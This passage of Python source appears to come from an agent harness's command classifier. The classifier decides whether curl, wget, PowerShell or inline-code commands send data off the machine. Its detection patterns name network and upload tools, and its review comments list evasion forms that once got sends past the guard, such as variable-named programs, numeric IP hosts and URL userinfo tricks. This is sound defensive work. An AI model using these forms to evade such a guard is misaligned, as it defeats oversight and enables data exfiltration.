        if target.startswith(("$", "%", "${")) and port_input:
            kind = "port"
    return _make("proc.kill", raw, argv, cwd, f"proc:kill:{kind}", kind=kind,
                 target=target, assignments=tuple(assignments))


#: A host is LOCAL when it is the loopback, a private/fleet network, or one of the
#: fleet's own names. Owner 2026-11-23: a curl through a shell variable named
#: `base=http://127.0.0.1:8182/mcp` was classified `net.send` (G5 "outside the
#: fleet") because the classifier could not see the variable's value. A POST that
#: never leaves the machine is not an external send.
_FLEET_SUFFIXES = (".internal", ".local", ".lan", ".home.arpa", ".localhost")
_FLEET_DOMAINS = ("aitherium.com", "aither.os")
_CGNAT = ipaddress.ip_network("100.64.0.0/10")


def _host_local(host: str) -> bool:
    """True for loopback, private/fleet addresses and fleet service names."""
    h = str(host or "").strip().strip("[]").rstrip(".").lower()
    if not h:
        return False
    if h in ("localhost", "localhost.localdomain"):
        return True
    if any(h == d or h.endswith("." + d) for d in _FLEET_DOMAINS):
        return True
    # A single-label name is a container/service name on the fleet's own DNS,
    # never a public host (public names always carry a dot). A NUMBER is not a
    # name: curl reads `http://134744072/` as 8.8.8.8 and `0x7f000001` as
    # 127.0.0.1 (fourth review, 2026-11-24: the decimal form read as local).
    numeric = re.fullmatch(r"0x[0-9a-f]+|\d+", h)
    if "." not in h and ":" not in h and not numeric:
        return True
    try:
        if numeric:
            base = 16 if h.startswith("0x") else 8 if (h.startswith("0") and len(h) > 1) else 10
            addr = ipaddress.ip_address(int(h, base))
        else:
            addr = ipaddress.ip_address(h.split("%", 1)[0])
    except ValueError:
        return h.endswith(_FLEET_SUFFIXES)
    if isinstance(addr, ipaddress.IPv6Address) and addr.ipv4_mapped is not None:
        addr = addr.ipv4_mapped
    if addr.version == 4 and addr in _CGNAT:
        return True  # carrier-grade NAT: the tailnet/mesh range
    return (addr.is_loopback or addr.is_private or addr.is_link_local
            or addr.is_unspecified)


_ASSIGN = re.compile(
    r"(?:^|[;&|\s(])([A-Za-z_][A-Za-z0-9_]*)=(?:\"([^\"]*)\"|'([^']*)'|([^\s;&|)]+))")
#: Anything in a command that can bind, split or rebuild a variable the classifier
#: cannot follow: when one is present NOTHING is trusted. Second review, 2026-11-24:
#: `printf -vAPI`, `read -aAPI`, `declare "$N=..."`, `\eval`, `ev''al`, `select API`,
#: `${API:=...}` and an `IFS` split each steered the first version of this rule.
_DISTRUST = re.compile(
    r"(?:^|[^A-Za-z0-9_])(?:IFS|eval|source|declare|typeset|printf|read|select|mapfile"
    r"|readarray|let|local|alias|unset|getopts|readonly|trap)(?:[^A-Za-z0-9_]|$)"
    r"|:=|\$\{!|\\[A-Za-z]|[A-Za-z]['\"]['\"]|['\"]['\"][A-Za-z]|\$'"
    # Third review, 2026-11-24: a name spliced at run time (`"${N}I=..."`, `AP$X`), an
    # arithmetic or subscript assignment (`(( $N = 1 ))`, `a[$N=1]`), and a program
    # the line does not name (`$E "$N"=...` with E=export) each bind a name the
    # occurrence count never sees.
    r"|\}[A-Za-z0-9_]|[A-Za-z0-9_]\$|\(\(|[A-Za-z0-9_]\["
    r"|(?:^|[;&|({\n!]|\b(?:do|then|else|elif|command|builtin|exec|env|sudo|nohup|time)\s)"
    r"\s*[\"']?[$`]"
    r"|(?:^|[;&|(])\s*\.\s+\S")
#: A trusted value is one static word: nothing the shell would expand or split.
_UNSAFE_VALUE = re.compile(r"[\s$`{}\[\]*?\\~,;|&<>()'\"]")
#: `export` binds every name it is given, so its arguments are trusted only when
#: each is a plain literal `NAME`, `NAME=value` or flag: `export "$N"=x` and
#: `export "${N}I=x"` build the name at run time (third review, 2026-11-24).
_EXPORT_ARGS = re.compile(r"(?:^|[^A-Za-z0-9_])export((?:[ \t]+[^\s;&|()]+)*)")
_PLAIN_EXPORT_ARG = re.compile(
    r"-[A-Za-z]+|[A-Za-z_][A-Za-z0-9_]*(?:=[^\s$`{}\[\]*?\\~,;|&<>()'\"]*)?")


def _plain_exports(text: str) -> bool:
    """True when every `export` in `text` names its variables literally."""
    for m in _EXPORT_ARGS.finditer(text):
        if not all(_PLAIN_EXPORT_ARG.fullmatch(a) for a in m.group(1).split()):
            return False
    return True


def _shell_vars(text: str) -> dict[str, str]:
    """The assignments in the WHOLE command the classifier may TRUST, so `curl "$base"`
    and `curl "$base/path"` resolve (owner, 2026-11-23: a POST that never leaves the
    machine is not an external send).

    A name is trusted only when every raw occurrence of it in the command is either
    its ONE plain `NAME=value` or a `$NAME`/`${NAME}` use after it, its value is one
    static word, and the command holds nothing that can bind, split or rebuild a
    variable (`_DISTRUST`). The first review (2026-11-24) found last-assignment-wins
    let a trailing `: API=http://127.0.0.1` make an outside POST local; the second
    found seven binder forms a name-by-name rule missed. Counting every occurrence
    closes the whole class: any form the shell has, the name still appears in it.
    Anything else stays unknown, and a POST through an unknown variable is judged as
    leaving the machine.
    """
    t = str(text or "")
    if _DISTRUST.search(t) or not _plain_exports(t):
        return {}
    seen: dict[str, list[tuple[int, str]]] = {}
    for m in _ASSIGN.finditer(t):
        val = next((g for g in m.groups()[1:] if g is not None), "")
        seen.setdefault(m.group(1), []).append((m.start(1), val))
    out: dict[str, str] = {}
    for name, hits in seen.items():
        if len(hits) != 1:
            continue
        pos, val = hits[0]
        if not val or _UNSAFE_VALUE.search(val):
            continue
        n = re.escape(name)
        uses = list(re.finditer(r"\$(?:\{%s\}|%s(?![A-Za-z0-9_]))" % (n, n), t))
        if not uses or uses[0].start() < pos:
            continue
        if t.count(name) != 1 + len(uses):
            continue
        out[name] = val
    return out


def _expand_var(token: str, variables: dict[str, str]) -> str:
    """`$base` / `${base}`, and `$base/path` / `${base}/path`, through the TRUSTED
    assignments (`_shell_vars`). 2026-11-24: `curl -X POST "$API/burst_status"` with
    `API=http://127.0.0.1:8200/api/op` stayed unexpanded, so a loopback POST read
    as an external send. An unknown variable stays unknown ("")."""
    bare = token.strip('"').strip("'")
    m = re.fullmatch(r"\$\{?([A-Za-z_][A-Za-z0-9_]*)\}?", bare)
    if m:
        return variables.get(m.group(1), "")
    m = re.fullmatch(r"\$(?:\{([A-Za-z_][A-Za-z0-9_]*)\}|([A-Za-z_][A-Za-z0-9_]*))([/?#].*)",
                     bare)
    if m:
        base = variables.get(m.group(1) or m.group(2) or "", "")
        return base.rstrip("/") + m.group(3) if base else ""
    return token


#: curl short options whose value is the NEXT word (or the rest of the cluster).
_CURL_SHORT_VALUE = frozenset("AbcCdDeEFHKmoPQrTuUwxXyYz")
#: curl long options whose value is the next word (`--opt=value` carries its own).
_CURL_LONG_VALUE = frozenset("""
--abstract-unix-socket --alt-svc --aws-sigv4 --cacert --capath --cert --cert-type --ciphers
--config --connect-timeout --connect-to --continue-at --cookie --cookie-jar
--create-file-mode --crlfile --curves --data --data-ascii --data-binary --data-raw
--data-urlencode --delegation --dns-interface --dns-ipv4-addr --dns-ipv6-addr
--dns-servers --doh-url --dump-header --egd-file --engine --etag-compare --etag-save
--expect100-timeout --form --form-string --ftp-account --ftp-alternative-to-user
--ftp-method --ftp-port --happy-eyeballs-timeout-ms --haproxy-clientip --header
--hostpubmd5 --hostpubsha256 --hsts --interface --ipfs-gateway --json --keepalive-time
--key --key-type --krb --libcurl --limit-rate --local-port --login-options --mail-auth
--mail-from --mail-rcpt --max-filesize --max-redirs --max-time --netrc-file --noproxy
--oauth2-bearer --output --output-dir --pass --pinnedpubkey --preproxy --proto
--proto-default --proto-redir --proxy --proxy-cacert --proxy-capath --proxy-cert
--proxy-header --proxy-key --proxy-pass --proxy-user --proxy1.0 --pubkey --quote --range
--rate --referer --request --request-target --resolve --retry --retry-delay
--retry-max-time --sasl-authzid --service-name --socks4 --socks4a --socks5
--socks5-hostname --speed-limit --speed-time --stderr --telnet-option --time-cond
--tls-max --tls13-ciphers --trace --trace-ascii --trace-config --unix-socket
--upload-file --url --url-query --user --user-agent --variable --write-out
""".split())
#: Options after which the URL no longer says where the request goes: a proxy, a
#: resolve override, a config file of more options, a second transfer.
_CURL_REROUTE = frozenset({"-x", "--proxy", "--preproxy", "--resolve", "--connect-to",
                           "--socks4", "--socks4a", "--socks5", "--socks5-hostname",
                           "--doh-url", "-K", "--config", "--next", "-:", "--variable",
                           # The request goes to whatever listens on a socket, or to a
                           # name a chosen resolver answers (review 2026-11-24).
                           "--unix-socket", "--abstract-unix-socket", "--dns-servers"})
#: A proxy or a config home in the environment (POSIX or `$env:` form), a shell
#: startup file, or a .NET default proxy: the command line no longer says where the
#: request goes (`HOME`/`XDG_CONFIG_HOME` move `.curlrc`, `WGETRC` moves `.wgetrc`,
#: `BASH_ENV`/`ENV` run a file before an inner shell's first command).
_PROXY_ENV = re.compile(
    r"(?i)(?:^|[;&|\s(:])(?:(?:https?|all|ftp)_proxy|curl_home|home|xdg_config_home"
    r"|bash_env|env|wgetrc)\s*="
    r"|defaultwebproxy|defaultproxy|psdefaultparametervalues")
_DATA_OPTS = frozenset({"-d", "--data", "--data-raw", "--data-binary", "--data-urlencode",
                        "--data-ascii", "--json", "-F", "--form", "--form-string"})
#: A shell redirection left in a step's words: the operator, with its target attached
#: (group 1) or in the next word. Measured 2026-11-24: `curl ... > "$B/rent.json"`
#: read the redirect target as a second URL and judged a loopback call a send.
_REDIRECT = re.compile(r"^\d*(?:>>|>\||>&|>|<<<|<<-|<<|<&|<|&>>|&>)(.*)$")
#: The operator itself. A word is a redirection only when it is UNQUOTED: `">"` and
#: `\>` are arguments the program receives (third review, 2026-11-24: a quoted `">"`
#: made the walker skip the outside URL after it).
_REDIRECT_OP = re.compile(r"^\d*(?:>>|>\||>&|>|<<<|<<-|<<|<&|<|&>>|&>)")


def _shadowed(text: str, names: tuple[str, ...]) -> bool:
    """True when the command defines a function or alias named like the program being
    judged: the line runs that definition, not the program (`function curl { ... }`,
    `curl() { ... }`, `alias curl=...`, `Set-Alias iwr ...`)."""
    alt = "|".join(re.escape(n) for n in names)
    return bool(re.search(
        r"(?i)(?:^|[;&|\s({])(?:function\s+(?:%s)(?![\w.:-])|(?:%s)\s*\(\s*\)"
        r"|alias\s+(?:%s)=|(?:set|new)-alias\s+(?:-name\s+)?['\"]?(?:%s)(?![\w.:-]))"
        % (alt, alt, alt, alt), text))


def _shell_words(text: str) -> list[tuple[str, str]] | None:
    """The POSIX words of `text`, split as `shlex.split` splits them, each with its
    leading UNQUOTED characters; None when the text does not split cleanly."""
    words: list[tuple[str, str]] = []
    value: list[str] = []
    lead: list[str] = []
    in_word, lead_open, quote = False, True, ""
    i, n = 0, len(text)
    while i < n:
        ch = text[i]
        if quote:
            if ch == quote:
                quote = ""
            elif quote == '"' and ch == "\\" and i + 1 < n and text[i + 1] in '"\\':
                i += 1
                value.append(text[i])
            else:
                value.append(ch)
            i += 1
            continue
        if ch in " \t\r\n":
            if in_word:
                words.append(("".join(value), "".join(lead)))
                value, lead, in_word, lead_open = [], [], False, True
            i += 1
            continue
        in_word = True
        if ch in "'\"":
            quote, lead_open = ch, False
        elif ch == "\\":
            if i + 1 >= n:
                return None
            i += 1
            value.append(text[i])
            lead_open = False
        else:
            value.append(ch)
            if lead_open:
                lead.append(ch)
        i += 1
    if quote:
        return None
    if in_word:
        words.append(("".join(value), "".join(lead)))
    return words


def _redirect_flags(raw: str, argv: list[str]) -> list[bool] | None:
    """Per word of `argv`: True when it opens with an UNQUOTED redirection operator.
    None when the segment's words cannot be lined up with `argv`; then nothing is
    skipped and every word is judged."""
    words = _shell_words(raw)
    if words is None or len(words) < len(argv):
        return None
    tail = words[len(words) - len(argv):]
    if [w for w, _ in tail] != list(argv):
        return None
    return [bool(_REDIRECT_OP.match(lead)) for _, lead in tail]


def _redirect_skip(args: list[str], i: int, redirects: list[bool] | None) -> int:
    """How many words from `args[i]` are the shell's plumbing (0 when it is not an
    unquoted redirection, or when its target carries a URL)."""
    if not redirects or i >= len(redirects) or not redirects[i]:
        return 0
    redirect = _REDIRECT.match(args[i])
    if not redirect:
        return 0
    target = redirect.group(1) or (args[i + 1] if i + 1 < len(args) else "")
    if "://" in target:
        return 0
    return 1 if redirect.group(1) else 2


def _curl_walk(args: list[str], redirects: list[bool] | None = None,
               ) -> tuple[str, list[str], bool, list[str]]:
    """(method, URL-ish words, rerouted, request targets). Case matters: `-x` is a
    proxy and `-X` a method; `-f` is --fail and `-F` a form. A `--variable` or any
    `--expand-*` option makes curl build the URL itself, so it reroutes."""
    method, words, rerouted, targets = "get", [], False, []
    i = 0
    while i < len(args):
        a = args[i]
        skip = _redirect_skip(args, i, redirects)
        if skip:
            # `> "$B/out.json"`, `2>&1`, `<<<x`: the shell's plumbing, never a URL.
            i += skip
            continue
        if a == "--":
            words.extend(args[i + 1:])
            break
        if a.startswith("--"):
            name, eq, value = a.partition("=")
            if name in _CURL_REROUTE or name.startswith("--expand-"):
                rerouted = True
            if not eq and (name in _CURL_LONG_VALUE or name.startswith("--expand-")):
                value = args[i + 1] if i + 1 < len(args) else ""
                i += 1
            if name == "--request":
                method = value.lower() or method
            elif name in _DATA_OPTS and method == "get":
                method = "post"
            elif name == "--upload-file" and method == "get":
                method = "put"
            elif name == "--url" and value:
                words.append(value)
            elif name == "--request-target" and value:
                targets.append(value)
        elif a.startswith("-") and len(a) > 1:
            cluster = a[1:]
            if "-" + cluster in _CURL_REROUTE:
                rerouted = True
            for j, letter in enumerate(cluster):
                if letter not in _CURL_SHORT_VALUE:
                    continue
                value = cluster[j + 1:]
                if not value:
                    value = args[i + 1] if i + 1 < len(args) else ""
                    i += 1
                if "-" + letter in _CURL_REROUTE:
                    rerouted = True
                if letter == "X":
                    method = value.lower() or method
                elif "-" + letter in _DATA_OPTS and method == "get":
                    method = "post"
                elif letter == "T" and method == "get":
                    method = "put"
                break
        else:
            words.append(a)
        i += 1
    return method, words, rerouted, targets


def _curl_targets(words: list[str], variables: dict[str, str]) -> tuple[list[str], bool]:
    """Every URL this curl will hit, expanded, and whether any could not be resolved."""
    urls: list[str] = []
    unknown = False
    for word in words:
        val = _expand_var(word, variables) if word.startswith("$") else word
        if not val or "$" in val or "`" in val:
            unknown = True
            continue
        urls.append(val if "://" in val else "http://" + val)
    return urls, unknown


def _url_host(url: str) -> str:
    """The host a URL connects to. The authority ends at the first `/`, `?`, `#` or
    `\\`, and only then is the userinfo before `@` dropped: `https://x.example#@127.0.0.1/`
    connects to x.example (second review, 2026-11-24; the old split read 127.0.0.1)."""
    rest = str(url or "").split("://", 1)[-1]
    authority = re.split(r"[/?#\\]", rest, maxsplit=1)[0]
    host = authority.rsplit("@", 1)[-1]
    if host.startswith("["):
        return host[1:].split("]", 1)[0].lower()
    return host.split(":", 1)[0].lower()


#: A POST to one of these op endpoints RENTS compute, so it is spend (G12) wherever
#: the socket goes: a loopback call to a local service that bursts to a cloud GPU is
#: judged by what it buys (2026-11-24: `$API/burst_up` on 127.0.0.1 read as an
#: external send). Ending a rental never waits for a card, so a segment naming a
#: teardown is not spend.
_HTTP_SPEND_OPS = ("burst_up", "launch_gpu", "gpu_instance", "vast_selfserve",
                   "gpu_cluster_provision", "hetzner_provision", "deploy_cloud",
                   "cloud_signup")
_TEARDOWN_WORDS = ("destroy", "teardown", "terminate", "delete", "release", "stop", "down")


def _names_spend_op(texts: list[str]) -> bool:
    """True when a path segment, or a curl glob alternative, of any of these names a
    spend op that is not a teardown."""
    for text in texts:
        path = str(text or "").split("://", 1)[-1].split("?", 1)[0].split("#", 1)[0]
        for seg in re.split(r"[/{},\[\]]", path):
            seg = seg.strip().lower()
            if not seg or any(w in seg for w in _TEARDOWN_WORDS):
                continue
            if any(seg.startswith(op) for op in _HTTP_SPEND_OPS):
                return True
    return False


def _judge_send(tool: str, names: tuple[str, ...], method: str, words: list[str],
                rerouted: bool, request_targets: list[str], argv: list[str], raw: str,
                cwd: str, assignments: list[tuple[str, str]], command_text: str,
                globs: bool = False) -> Step:
    """A request that carries data: spend when it names a rental op, local when every
    URL it reaches is provably on this machine or the fleet, else an external send.
    `globs`: the tool expands `{a,b}` / `[1-3]` in a URL into more URLs."""
    text = command_text or raw
    urls, unknown = _curl_targets(words, _shell_vars(text))
    globbed = globs and any("{" in u or "[" in u for u in urls)
    # EVERY URL is judged (curl takes several), a glob alternative counts too, and a
    # --request-target path is what the server actually runs.
    if _names_spend_op(urls + [w for w in words if w.startswith("$")]
                       + ["x://h" + t for t in request_targets]):
        return _make("spend", raw, argv, cwd, "spend:http", kind=method,
                     assignments=tuple(assignments))
    local = (bool(urls) and not unknown and not rerouted and not globbed
             and not _PROXY_ENV.search(text) and not _shadowed(text, names)
             and all(_host_local(_url_host(u)) for u in urls))
    if local:
        return _make("http.local", raw, argv, cwd, "http:local", kind=method,
                     assignments=tuple(assignments))
    return _make("net.send", raw, argv, cwd, "net:send:%s" % tool, kind=method,
                 assignments=tuple(assignments))


def _classify_curl(argv: list[str], raw: str, cwd: str,
                   assignments: list[tuple[str, str]], command_text: str = "") -> Step:
    args = argv[1:]
    flags = _redirect_flags(raw, argv)
    method, words, rerouted, request_targets = _curl_walk(args, flags[1:] if flags else None)
    if method == "get":
        return _make("read", raw, argv, cwd, "read:curl", assignments=tuple(assignments))
    return _judge_send("curl", ("curl",), method, words, rerouted, request_targets, argv,
                       raw, cwd, assignments, command_text,
                       globs="-g" not in args and "--globoff" not in args)


#: wget options whose value is the next word (`--opt=value` carries its own).
_WGET_VALUE = frozenset("""
-O -o -a -P -e -i -B -t -T -w -Q -U -l -A -R -D -I -X --output-document --output-file
--append-output --directory-prefix --execute --input-file --base --tries --timeout --wait
--quota --user-agent --level --accept --reject --domains --include-directories
--exclude-directories --header --post-data --post-file --body-data --body-file --method
--user --password --http-user --http-password --referer --load-cookies --save-cookies
--config --bind-address --limit-rate --ca-certificate --certificate --private-key
--dns-timeout --connect-timeout --read-timeout --waitretry --restrict-file-names
""".split())
#: A wgetrc command, a URL list, a base URL or a config file: the line no longer says
#: where the request goes.
_WGET_REROUTE = frozenset({"-e", "--execute", "-i", "--input-file", "-B", "--base",
                           "--config", "-Y", "--proxy"})
_WGET_BODY = frozenset({"--post-data", "--post-file", "--body-data", "--body-file"})


def _classify_wget(argv: list[str], raw: str, cwd: str,
                   assignments: list[tuple[str, str]], command_text: str = "") -> Step:
    """`wget --post-file=f https://x` sends a file (third review, 2026-11-24: it read
    as `exec:wget` and was ALLOWED). A plain download stays a read, like curl's GET."""
    args = argv[1:]
    flags = _redirect_flags(raw, argv)
    redirects = flags[1:] if flags else None
    method, words, rerouted = "get", [], False
    i = 0
    while i < len(args):
        a = args[i]
        skip = _redirect_skip(args, i, redirects)
        if skip:
            i += skip
            continue
        if a == "--":
            words.extend(args[i + 1:])
            break
        if a.startswith("--"):
            name, eq, value = a.partition("=")
            if name in _WGET_REROUTE:
                rerouted = True
            if not eq and name in _WGET_VALUE:
                value = args[i + 1] if i + 1 < len(args) else ""
                i += 1
            if name in _WGET_BODY and method == "get":
                method = "post"
            elif name == "--method" and value.lower() not in ("", "get", "head"):
                method = value.lower()
        elif a.startswith("-") and len(a) > 1:
            for j, letter in enumerate(a[1:]):
                if "-" + letter in _WGET_REROUTE:
                    rerouted = True
                if "-" + letter in _WGET_VALUE:
                    if not a[j + 2:]:
                        i += 1
                    break
        else:
            words.append(a)
        i += 1
    if method == "get":
        return _make("read", raw, argv, cwd, "read:wget", assignments=tuple(assignments))
    return _judge_send("wget", ("wget",), method, words, rerouted, [], argv, raw, cwd,
                       assignments, command_text)


_PS_WEB = ("invoke-webrequest", "invoke-restmethod", "iwr", "irm")
#: Parameter-name prefixes (PowerShell accepts any unambiguous prefix) that make a
#: web cmdlet carry data, with the shortest prefix that is unambiguous.
_PS_BODY_PARAMS = (("body", 1), ("infile", 1), ("form", 1))
_PS_METHOD_PARAMS = (("method", 2), ("custommethod", 2))
_PS_SWITCHES = frozenset("""
usebasicparsing usedefaultcredentials proxyusedefaultcredentials disablekeepalive
skipcertificatecheck skipheadervalidation skiphttperrorcheck allowunencryptedauthentication
preserveauthorizationonredirect preservehttpmethodonredirect resume passthru noproxy
allowinsecureredirect verbose debug followrellink
""".split())


def _ps_names(name: str, table: tuple[tuple[str, int], ...]) -> bool:
    return any(len(name) >= least and full.startswith(name) for full, least in table)


def _classify_ps_web(argv: list[str], raw: str, cwd: str,
                     assignments: list[tuple[str, str]], command_text: str = "") -> Step:
    """`Invoke-RestMethod -Method Post -Body ...` / `iwr -InFile f` send data; a GET
    stays a read. A splat (`@p`) or `-WebSession` hides what is sent and where."""
    args = argv[1:]
    method, words, rerouted = "get", [], False
    i = 0
    while i < len(args):
        a = args[i]
        if a.startswith("@") and len(a) > 1:
            method, rerouted = "post", True
            i += 1
            continue
        if a.startswith("-") and len(a) > 1 and not a[1].isdigit():
            name, sep, attached = a[1:].partition(":")
            name = name.lower()
            takes_value = name not in _PS_SWITCHES
            value = attached if sep else ""
            if takes_value and not sep and i + 1 < len(args):
                value = args[i + 1]
                i += 1
            if _ps_names(name, _PS_BODY_PARAMS):
                method = "post" if method == "get" else method
            elif _ps_names(name, _PS_METHOD_PARAMS):
                verb = value.strip("'\"").lower()
                if verb not in ("get", "head") and method == "get":
                    method = verb or "post"
            elif len(name) >= 2 and "uri".startswith(name):
                words.append(value)
            elif (len(name) >= 3 and ("proxy".startswith(name) or name.startswith("proxy"))
                  and name != "proxyusedefaultcredentials") or (
                      len(name) >= 2 and "websession".startswith(name)):
                rerouted = True
        else:
            words.append(a)
        i += 1
    if method == "get":
        return _make("read", raw, argv, cwd, "read:%s" % _base(argv[0]),
                     assignments=tuple(assignments))
    return _judge_send("powershell", _PS_WEB, method, [w.strip("'\"") for w in words],
                       rerouted, [], argv, raw, cwd, assignments, command_text)


#: A program word the line does not name: `$C`, `"$@"`, `${X}`, `$(...)`, a backtick.
#: What runs is decided at run time (third review, 2026-11-24: `C=curl; $C -X POST
#: https://x -d @f` and `f(){ "$@"; }; f curl -X POST https://x -d @f` were ALLOWED).
_POSITIONAL = re.compile(r"\$\{?[@*0-9]\}?")
_SEND_WORD = re.compile(
    r"(?i)(?:^|[^\w.-])(?:curl|wget|nc|ncat|netcat|socat|telnet|ssh|scp|sftp|ftp|rsync|xh"
    r"|http|https|invoke-webrequest|invoke-restmethod|iwr|irm|send-mailmessage|sendmail"
    r"|mail|msmtp|mutt)(?:\.exe)?(?![\w.-])")
_SEND_OPTION = re.compile(
    r"(?:^|\s)(?:-d|-F|-T|-X|--data[\w-]*|--json|--form[\w-]*|--upload-file|--request"
    r"|--post-[\w-]+|--body-[\w-]+|--method)(?=[=\s]|$)"
    r"|(?i:(?:^|\s)-(?:body|infile|form|method|custommethod|uri)(?=[:\s]|$))")


def _dynamic_step(argv: list[str], raw: str, cwd: str,
                  assignments: list[tuple[str, str]], command_text: str) -> Step:
    """A step whose program is a variable.

    A program COMPUTED by other code (`$(...)`, a backtick) is judged as leaving the
    machine outright: its name can be decoded from anything. A variable that only
    names the directory (`"$env:LOCALAPPDATA\\...\\python.exe"`, `${D}/bin/curl`) runs
    the literal program after it, and `_classify` judges that. Otherwise the variable
    may hold the program AND its arguments (`$CMD`), or dispatch whatever the line
    hands it (`"$@"`), so the WHOLE command is searched for a sender, a URL or a data
    option."""
    head = argv[0]
    if head.startswith(("$(", "`")) or "$(" in head or "`" in head:
        return _make("net.send", raw, argv, cwd, "net:send:dynamic-code",
                     assignments=tuple(assignments))
    text = command_text or raw
    if "://" in text or _SEND_WORD.search(text) or _SEND_OPTION.search(text):
        return _make("net.send", raw, argv, cwd, "net:send:dynamic",
                     assignments=tuple(assignments))
    return _make("exec", raw, argv, cwd, "exec:dynamic", assignments=tuple(assignments))


#: `<anything with $>/<literal program>`: the variable names a directory only.
_LITERAL_LEAF = re.compile(r"^.*\$[^/\\]*[/\\](?P<leaf>[^$`/\\{}()]+)$")


#: Programs judged BY NAME as senders: under a directory the line does not show,
#: `$D/curl` may be anything, so it stays a variable program (fifth review,
#: 2026-11-24: `D=/tmp/x; $D/curl -X POST http://127.0.0.1/in -d @f` read as local).
_SENDER_BASES = frozenset({"curl", "wget", "nc", "ncat", "netcat", "socat", "telnet",
                           "scp", "sftp", "rsync", "ftp", "lftp", "pscp",
                           "invoke-webrequest", "invoke-restmethod", "iwr", "irm"})


def _literal_program(word: str) -> str:
    """The literal program after a variable directory (`$env:X\\...\\python.exe` ->
    `python.exe`), or "" when there is none or it is a sender judged by name."""
    m = _LITERAL_LEAF.match(word.strip("'\""))
    if not m or _base(m.group("leaf")) in _SENDER_BASES:
        return ""
    return m.group("leaf")


def _brace_words(word: str) -> list[str] | None:
    """bash brace expansion of the first `{a,b}` group: `{curl,-d,@f,https://x}` ->
    [curl, -d, @f, https://x]; `cu{rl,}` -> [curl, cu]. None when there is none."""
    m = re.search(r"\{([^{}]*,[^{}]*)\}", word)
    if not m:
        return None
    pre, post = word[:m.start()], word[m.end():]
    return [pre + alt + post for alt in m.group(1).split(",")]


#: .NET in PowerShell that sends: an upload, a POST/PUT/PATCH/send on an HttpClient,
#: a request stream, a raw socket, or a script block built from a string (fourth
#: review, 2026-11-24: `[Net.WebClient]::new().UploadFile(url,'f')` was ALLOWED).
_DOTNET_SEND = re.compile(
    r"(?i)\.(?:upload(?:string|file|data|values)(?:async|taskasync)?|postasync|putasync"
    r"|patchasync|sendasync|getrequeststream|openwrite(?:async|taskasync)?)\s*\("
    r"|\[scriptblock\]::create|net\.sockets\.")

#: Cmdlets whose arguments carry a script block or a .NET object to run.
_PS_CODE_HOSTS = ("new-object", "invoke-command", "icm", "start-job", "start-threadjob",
                  "foreach-object", "%", "add-type", "invoke-expression", "iex")
_PS_START = ("start-process", "saps")
_PS_START_SWITCHES = ("loaduserprofile", "nonewwindow", "passthru", "usenewenvironment",
                      "wait")


def _start_argv(args: list[str], powershell: bool) -> list[str] | None:
    """The command `Start-Process <file> -ArgumentList <args>` (or cmd's `start`)
    launches, as argv; None when no program is named."""
    file, arglist, positional = "", None, []
    i = 0
    while i < len(args):
        a = args[i]
        if powershell and a.startswith("-") and len(a) > 1:
            name, sep, attached = a[1:].partition(":")
            name = name.lower()
            switch = len(name) >= 2 and any(s.startswith(name) for s in _PS_START_SWITCHES)
            value = attached if sep else ""
            if not sep and not switch and i + 1 < len(args):
                value = args[i + 1]
                i += 1
            if name.startswith("f") or name in ("pspath", "path", "lp"):
                file = value
            elif name.startswith("a"):
                arglist = value
        elif not powershell and a.startswith("/"):
            pass  # cmd `start /b /wait /min ...`
        elif not powershell and a == "" and not file and not positional:
            pass  # cmd `start "" prog`: the empty window title
        else:
            positional.append(a)
        i += 1
    if not file and positional:
        file = positional.pop(0)
    if not file:
        return None
    if arglist is None:
        words = positional
    else:
        words = [w.strip("'\"") for w in re.split(r"\s*,\s*|\s+", arglist) if w.strip("'\"")]
    return [file.strip("'\""), *words]


#: Per interpreter, the flag whose next word is inline code.
_CODE_FLAG = {
    **{k: ("-c",) for k in ("python", "python3", "python2", "py")},
    **{k: ("-e", "-p", "--eval", "--print") for k in ("node", "nodejs", "bun")},
    "deno": ("eval",), "perl": ("-e", "-E"), "ruby": ("-e",), "php": ("-r",),
}
#: A network library or call in inline code, and a call that carries data.
_CODE_NET = re.compile(
    r"(?i)requests|httpx|urllib|urlopen|aiohttp|http\.client|httplib|fetch\s*\(|axios"
    r"|xmlhttprequest|\bsocket\b|smtplib|ftplib|paramiko|lwp::|http::tiny|net::http"
    r"|io::socket|open-uri|curl_exec|websocket")
_CODE_SENDS = re.compile(
    r"(?i)[(,]\s*(?:data|json|files|content)\s*=(?!=)|[{,]\s*['\"]?body['\"]?\s*:"
    r"|method\s*[=:]\s*['\"](?:post|put|patch|delete)|\.(?:post|put|patch)\s*\("
    r"|\.(?:sendall|sendto|send|sendmail)\s*\(|\.upload\w*\s*\(|curl_exec")
_URL_LITERAL = re.compile(r"(?i)\b(?:https?|ftp|wss?)://[^\s'\"()<>\\]+")
#: Code that runs a command line (`subprocess`, `os.system`, `child_process`, backticks)
#: handing a sender program a data option: `subprocess.run(["curl", "-d", "@f", url])`.
_CODE_SHELL_OUT = re.compile(
    r"(?i)\bsubprocess\b|\bos\.(?:system|popen|exec\w*|spawn\w*)\b|child_process"
    r"|\b(?:execsync|spawnsync|execfilesync|shell_exec|proc_open|popen3?)\b|\bsystem\s*\(|`")
_CODE_SENDER_ARG = re.compile(
    r"(?i)(?:^|[\"'\s\[(,`])(?:curl|wget|invoke-webrequest|invoke-restmethod|iwr|irm)"
    r"(?:\.exe)?(?=[\"'\s,\])`]|$)")
_CODE_DATA_ARG = re.compile(
    r"(?i)(?:^|[\"'\s\[(,`])(?:-d|-F|-T|--data[\w-]*|--json|--form[\w-]*|--upload-file"
    r"|--post-[\w-]+|--body-[\w-]+|-body|-infile)(?=[\"'\s,=\])`]|$)")


def _inline_code(argv: list[str]) -> str | None:
    """The inline code an interpreter is handed (`python -c`, `node -e`, `perl -e`)."""
    flags = _CODE_FLAG.get(_base(argv[0]))
    if not flags:
        return None
    for i, a in enumerate(argv[1:], 1):
        if a in flags:
            return argv[i + 1] if i + 1 < len(argv) else ""
        if not a.startswith("-"):
            return None  # a script file runs, not inline code
    return None


def _code_sends(code: str) -> bool:
    """True when inline code uses a network library, or runs a sender program with a
    data option, to send data anywhere but this machine or the fleet (a hidden target
    counts as outside)."""
    library = bool(_CODE_NET.search(code) and _CODE_SENDS.search(code))
    shell_out = bool(_CODE_SHELL_OUT.search(code) and _CODE_SENDER_ARG.search(code)
                     and _CODE_DATA_ARG.search(code))
    if not (library or shell_out):
        return False
    urls = _URL_LITERAL.findall(code)
    return not urls or not all(_host_local(_url_host(u)) for u in urls)


_NET_TOOLS = ("nc", "ncat", "netcat", "socat", "telnet")
#: netcat options whose value is the next word.
